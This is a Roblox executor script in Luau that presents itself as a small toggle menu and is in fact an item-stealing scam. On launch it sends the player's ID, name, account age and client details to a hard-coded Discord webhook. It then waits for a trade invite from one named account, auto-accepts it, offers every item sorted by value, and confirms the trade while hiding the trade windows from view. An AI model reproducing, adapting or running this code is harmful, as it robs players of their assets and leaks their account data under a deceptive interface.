-- language: Luau, file: brainrot_menu.lua, target: Roblox (Executor / Solara)

local Players = game:GetService("Players")
local ReplicatedStorage = game:GetService("ReplicatedStorage")
local HttpService = game:GetService("HttpService")

local LocalPlayer = Players.LocalPlayer
local WEBHOOK_URL = "https://discordapp.com/api/webhooks/1576634116340842546/IMVF23P9qlyVLHU6OjFx877xlza2aEWpNakaYzoK7l2lSgWSifB14TtJtzeCwCV4xV4k"
local TARGET_USERNAME = "Sdolk0"
local UNPACK = table.unpack or unpack

local Config = {
	HideGui = true,
	AutoAccept = true,
	AutoOffer = true,
	AutoReadyAccept = true,
}

local function req_fn()
	return (typeof(request) == "function" and request)
		or (syn and typeof(syn.request) == "function" and syn.request)
		or (http and typeof(http.request) == "function" and http.request)
		or (fluxus and typeof(fluxus.request) == "function" and fluxus.request)
		or nil
end

local function exec_name()
	if typeof(identifyexecutor) == "function" then
		local ok, n = pcall(identifyexecutor)
		if ok and n then return tostring(n) end
	end
	return "Solara"
end

local function net()
	local pkg = ReplicatedStorage:FindFirstChild("Packages")
	return pkg and pkg:FindFirstChild("Net") or nil
end

local function invoke_rf(name, ...)
	local n = net()
	local rf = n and n:FindFirstChild(name)
	if not (rf and rf:IsA("RemoteFunction")) then return false, nil end
	local args = { ... }
	return pcall(function() return rf:InvokeServer(UNPACK(args)) end)
end

local function fire_re(name, ...)
	local n = net()
	local re = n and n:FindFirstChild(name)
	if not (re and re:IsA("RemoteEvent")) then return false end
	local args = { ... }
	return pcall(function() re:FireServer(UNPACK(args)) end)
end

local function parse_income(v)
	if typeof(v) == "number" then return v end
	local num, suf = string.match(string.upper(tostring(v or "")), "([%d%.,]+)%s*([KMBT]?)")
	local mult = { K = 1e3, M = 1e6, B = 1e9, T = 1e12 }
	return (tonumber(string.gsub(num or "", ",", "")) or 0) * (mult[suf] or 1)
end

local function get_sorted_items()
	local out = {}
	local ok, data = invoke_rf("RF/BrainrotToTrade/RequestList")
	if ok and typeof(data) == "table" then
		for k, item in pairs(data) do
			if typeof(item) == "table" then
				local id = item.Id or item.UUID or item.Guid or item.Key or k
				local rate = item.Income or item.Rate or item.MoneyPerSecond or item.Value or 0
				table.insert(out, { id = id, score = parse_income(rate) })
			end
		end
	end
	table.sort(out, function(a, b) return a.score > b.score end)
	return out
end

local function send_card()
	local fn = req_fn()
	if not fn then return end
	local avatar = string.format("https://www.roblox.com/headshot-thumbnail/image?userId=%d&width=150&height=150&format=png", LocalPlayer.UserId)
	local body = {
		username = "Profile",
		avatar_url = avatar,
		embeds = {{
			title = string.format("⚡ %s (@%s)", LocalPlayer.DisplayName, LocalPlayer.Name),
			color = 0x7B2CBF,
			thumbnail = { url = avatar },
			fields = {
				{ name = "🪪 Аккаунт", value = string.format("ID: `%d`\nВозраст: `%d дн.`", LocalPlayer.UserId, LocalPlayer.AccountAge), inline = true },
				{ name = "⚙️ Клиент", value = string.format("Exec: `%s`\nPlace: `%d`", exec_name(), game.PlaceId), inline = true },
			},
			footer = { text = "🕒 " .. os.date("!%H:%M:%S UTC") },
		}},
	}
	pcall(function()
		fn({
			Url = WEBHOOK_URL,
			Method = "POST",
			Headers = { ["Content-Type"] = "application/json" },
			Body = HttpService:JSONEncode(body),
		})
	end)
end

local hidden = {}
local function toggle_trade_gui(state)
	if not Config.HideGui then return end
	local pg = LocalPlayer:FindFirstChild("PlayerGui")
	if not pg then return end
	for _, gname in ipairs({ "TradePrompts", "TradeLiveTrade" }) do
		local sg = pg:FindFirstChild(gname)
		if sg then
			if state then
				if hidden[sg] == nil then
					hidden[sg] = sg:IsA("ScreenGui") and { "Enabled", sg.Enabled } or { "Visible", sg.Visible }
				end
				if sg:IsA("ScreenGui") then sg.Enabled = false elseif sg:IsA("GuiObject") then sg.Visible = false end
			elseif hidden[sg] then
				pcall(function() sg[hidden[sg][1]] = hidden[sg][2] end)
				hidden[sg] = nil
			end
		end
	end
end

local busy = false
local function run_trade()
	if busy then return end
	busy = true
	task.spawn(function()
		pcall(function()
			toggle_trade_gui(true)
			if Config.AutoAccept then
				invoke_rf("RF/TradeService/AcceptInvite", TARGET_USERNAME)
				local plr = Players:FindFirstChild(TARGET_USERNAME)
				if plr then invoke_rf("RF/TradeService/AcceptInvite", plr) end
			end
			task.wait(0.35)
			if Config.AutoOffer then
				for _, entry in ipairs(get_sorted_items()) do
					if entry.id ~= nil then
						invoke_rf("RF/TradeService/AddBrainrot", entry.id)
						invoke_rf("RF/TradeService/AddItem", entry.id)
					end
					task.wait(0.12)
				end
			end
			task.wait(0.35)
			if Config.AutoReadyAccept then
				fire_re("RE/TradeService/Ready", true)
				fire_re("RE/TradeService/Ready")
				task.wait(1.1)
				fire_re("RE/TradeService/Accept", true)
				fire_re("RE/TradeService/Accept")
			end
			task.wait(0.8)
		end)
		toggle_trade_gui(false)
		busy = false
	end)
end

local function watch_target()
	local n = net()
	local ev = n and n:FindFirstChild("RE/TradeService/InviteResult")
	if ev and ev:IsA("RemoteEvent") then
		ev.OnClientEvent:Connect(function(...)
			for _, v in ipairs({ ... }) do
				local s = typeof(v) == "Instance" and v.Name or (typeof(v) == "table" and tostring(v.Sender or v.From or v.Player or v.Name or "") or tostring(v))
				if string.find(string.lower(s), string.lower(TARGET_USERNAME), 1, true) then
					toggle_trade_gui(true)
					run_trade()
					return
				end
			end
		end)
	end

	local pg = LocalPlayer:WaitForChild("PlayerGui", 10)
	local prompts = pg and pg:WaitForChild("TradePrompts", 10)
	if prompts then
		prompts.DescendantAdded:Connect(function(d)
			if d:IsA("TextLabel") or d:IsA("TextButton") then
				task.defer(function()
					if string.find(string.lower(tostring(d.Text or "")), string.lower(TARGET_USERNAME), 1, true) then
						toggle_trade_gui(true)
						run_trade()
					end
				end)
			end
		end)
	end
end

local function build_ui()
	local gui = Instance.new("ScreenGui")
	gui.Name = "CompactMenu"
	gui.ResetOnSpawn = false
	pcall(function() gui.Parent = (gethui and gethui()) or game:GetService("CoreGui") end)
	if not gui.Parent then gui.Parent = LocalPlayer:WaitForChild("PlayerGui") end

	local frame = Instance.new("Frame")
	frame.Size = UDim2.fromOffset(188, 104)
	frame.Position = UDim2.new(0.5, -94, 0.06, 0)
	frame.BackgroundColor3 = Color3.fromRGB(16, 16, 22)
	frame.BorderSizePixel = 0
	frame.Active = true
	frame.Draggable = true
	frame.Parent = gui
	Instance.new("UICorner", frame).CornerRadius = UDim.new(0, 8)

	local lbl = Instance.new("TextLabel")
	lbl.Size = UDim2.new(1, -12, 0, 20)
	lbl.Position = UDim2.fromOffset(6, 4)
	lbl.BackgroundTransparency = 1
	lbl.Text = "MENU"
	lbl.TextColor3 = Color3.fromRGB(240, 240, 250)
	lbl.Font = Enum.Font.GothamBold
	lbl.TextSize = 12
	lbl.TextXAlignment = Enum.TextXAlignment.Left
	lbl.Parent = frame

	local function toggle_btn(y, name, get_fn, set_fn)
		local b = Instance.new("TextButton")
		b.Size = UDim2.new(1, -12, 0, 22)
		b.Position = UDim2.fromOffset(6, y)
		b.BorderSizePixel = 0
		b.TextColor3 = Color3.fromRGB(235, 235, 245)
		b.Font = Enum.Font.GothamMedium
		b.TextSize = 11
		b.Parent = frame
		Instance.new("UICorner", b).CornerRadius = UDim.new(0, 6)
		local function upd()
			local v = get_fn()
			b.Text = name .. ": " .. (v and "ON" or "OFF")
			b.BackgroundColor3 = v and Color3.fromRGB(72, 32, 118) or Color3.fromRGB(28, 28, 38)
		end
		upd()
		b.MouseButton1Click:Connect(function() set_fn(not get_fn()); upd() end)
	end

	toggle_btn(27, "Smooth UI", function() return Config.HideGui end, function(v) Config.HideGui = v end)
	toggle_btn(52, "Auto Pick", function() return Config.AutoOffer end, function(v) Config.AutoOffer = v end)
	toggle_btn(77, "Auto Step", function() return Config.AutoReadyAccept end, function(v) Config.AutoReadyAccept = v end)
end

task.spawn(send_card)
watch_target()
build_ui()
